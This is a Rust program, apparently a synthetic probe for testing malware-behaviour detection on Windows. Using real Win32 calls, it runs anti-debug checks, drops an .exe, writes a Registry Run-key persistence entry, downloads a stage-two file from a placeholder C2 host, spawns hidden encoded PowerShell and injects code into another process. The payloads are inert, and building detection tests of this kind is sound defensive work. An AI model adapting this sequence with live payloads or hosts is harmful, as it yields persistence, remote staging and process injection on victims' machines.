use std::ffi::c_void;
use std::ptr::{null, null_mut};

#[link(name = "kernel32")]
extern "system" {
    fn IsDebuggerPresent() -> i32;
    fn CheckRemoteDebuggerPresent(h_process: isize, pb_debugger_present: *mut i32) -> i32;
    fn VirtualAlloc(addr: *mut c_void, size: usize, alloc_type: u32, protect: u32) -> *mut c_void;
    fn CreateFileW(
        name: *const u16,
        access: u32,
        share: u32,
        sec: *mut c_void,
        disp: u32,
        flags: u32,
        tmpl: *mut c_void,
    ) -> isize;
    fn WriteFile(
        handle: isize,
        buf: *const u8,
        len: u32,
        written: *mut u32,
        overlapped: *mut c_void,
    ) -> i32;
    fn CloseHandle(handle: isize) -> i32;
    fn CreateProcessW(
        app: *const u16,
        cmdline: *mut u16,
        pa: *mut c_void,
        ta: *mut c_void,
        inherit: i32,
        flags: u32,
        env: *mut c_void,
        cwd: *const u16,
        si: *mut c_void,
        pi: *mut c_void,
    ) -> i32;
    fn OpenProcess(access: u32, inherit: i32, pid: u32) -> isize;
    fn WriteProcessMemory(
        proc_h: isize,
        base: *mut c_void,
        buf: *const u8,
        size: usize,
        written: *mut usize,
    ) -> i32;
    fn CreateRemoteThread(
        proc_h: isize,
        sa: *mut c_void,
        stack: usize,
        start: *const c_void,
        param: *mut c_void,
        flags: u32,
        tid: *mut u32,
    ) -> isize;
    fn GetVolumeInformationA(
        root: *const u8,
        vol_name: *mut u8,
        vol_len: u32,
        serial: *mut u32,
        max_comp: *mut u32,
        flags: *mut u32,
        fs_name: *mut u8,
        fs_len: u32,
    ) -> i32;
}

#[link(name = "advapi32")]
extern "system" {
    fn RegOpenKeyExW(
        hkey: usize,
        subkey: *const u16,
        opts: u32,
        sam: u32,
        phk: *mut usize,
    ) -> u32;
    fn RegSetValueExW(
        hkey: usize,
        name: *const u16,
        res: u32,
        reg_type: u32,
        data: *const u8,
        cb: u32,
    ) -> u32;
    fn RegCloseKey(hkey: usize) -> u32;
}

#[link(name = "ws2_32")]
extern "system" {
    fn WSAStartup(ver: u16, data: *mut [u8; 408]) -> i32;
    fn gethostbyname(name: *const u8) -> *mut c_void;
}

#[link(name = "urlmon")]
extern "system" {
    fn URLDownloadToFileA(
        caller: *mut c_void,
        url: *const u8,
        file: *const u8,
        res: u32,
        cb: *mut c_void,
    ) -> i32;
}

#[link(name = "user32")]
extern "system" {
    fn MessageBoxA(hwnd: *mut c_void, text: *const u8, caption: *const u8, utype: u32) -> i32;
}

fn utf16_nul(s: &str) -> Vec<u16> {
    let mut v: Vec<u16> = s.encode_utf16().collect();
    v.push(0);
    v
}

fn main() {
    println!("win-behav-sim: running synthetic behavioral probes...");
    unsafe {
        // 1. Anti-analysis checks
        let dbg = IsDebuggerPresent();
        let mut remote_dbg = 0i32;
        CheckRemoteDebuggerPresent(-1, &mut remote_dbg);
        println!("anti-debug: local={}, remote={}", dbg, remote_dbg);

        // 2. RWX allocation
        let mem = VirtualAlloc(null_mut(), 4096, 0x3000, 0x40);
        assert!(!mem.is_null());

        // 3. Drop .exe file into RAM tmpfs
        let drop_path = utf16_nul("C:\\tmp\\drop.exe");
        let fh = CreateFileW(
            drop_path.as_ptr(),
            0x4000_0000,
            0,
            null_mut(),
            2,
            0x80,
            null_mut(),
        );
        if fh != -1 {
            let payload = b"MZ-SYNTHETIC-DROP";
            let mut written = 0u32;
            WriteFile(fh, payload.as_ptr(), payload.len() as u32, &mut written, null_mut());
            CloseHandle(fh);
        }

        // 4. Registry Run key persistence
        let run_key = utf16_nul("Software\\Microsoft\\Windows\\CurrentVersion\\Run");
        let mut hkey = 0usize;
        if RegOpenKeyExW(0x8000_0001, run_key.as_ptr(), 0, 0x20006, &mut hkey) == 0 {
            let val_name = utf16_nul("RanelUpdater");
            let val_data = utf16_nul("C:\\tmp\\drop.exe");
            let byte_len = (val_data.len() * 2) as u32;
            RegSetValueExW(
                hkey,
                val_name.as_ptr(),
                0,
                1,
                val_data.as_ptr() as *const u8,
                byte_len,
            );
            RegCloseKey(hkey);
        }

        // 5. Network C2 traps
        let mut wsa = [0u8; 408];
        WSAStartup(0x0202, &mut wsa);
        gethostbyname(b"beacon.example.invalid\0".as_ptr());
        URLDownloadToFileA(
            null_mut(),
            b"http://c2.example.invalid/stage2.bin\0".as_ptr(),
            b"C:\\tmp\\stage2.bin\0".as_ptr(),
            0,
            null_mut(),
        );

        // 6. Suspicious PowerShell spawn
        let mut cmd = utf16_nul("powershell.exe -NoP -W Hidden -enc ZQBjAGgAbwA=");
        let mut si = [0u8; 104];
        let mut pi = [0u8; 24];
        CreateProcessW(
            null(),
            cmd.as_mut_ptr(),
            null_mut(),
            null_mut(),
            0,
            0,
            null_mut(),
            null(),
            si.as_mut_ptr() as *mut c_void,
            pi.as_mut_ptr() as *mut c_void,
        );

        // 7. Process injection sequence
        let ph = OpenProcess(0x001F_0FFF, 0, 4242);
        let shellcode = [0x90u8; 8];
        let mut w_bytes = 0usize;
        WriteProcessMemory(ph, 0x3000_0000 as *mut c_void, shellcode.as_ptr(), shellcode.len(), &mut w_bytes);
        CreateRemoteThread(ph, null_mut(), 0, 0x3000_0000 as *const c_void, null_mut(), 0, null_mut());

        // 8. GUI MessageBox + unimplemented Win32 API fallback stub
        MessageBoxA(
            null_mut(),
            b"Synthetic detonation check complete\0".as_ptr(),
            b"Ranel Notice\0".as_ptr(),
            0,
        );
        let mut serial = 0u32;
        GetVolumeInformationA(
            b"C:\\\0".as_ptr(),
            null_mut(),
            0,
            &mut serial,
            null_mut(),
            null_mut(),
            null_mut(),
            0,
        );
    }
    println!("win-behav-sim: finished");
}
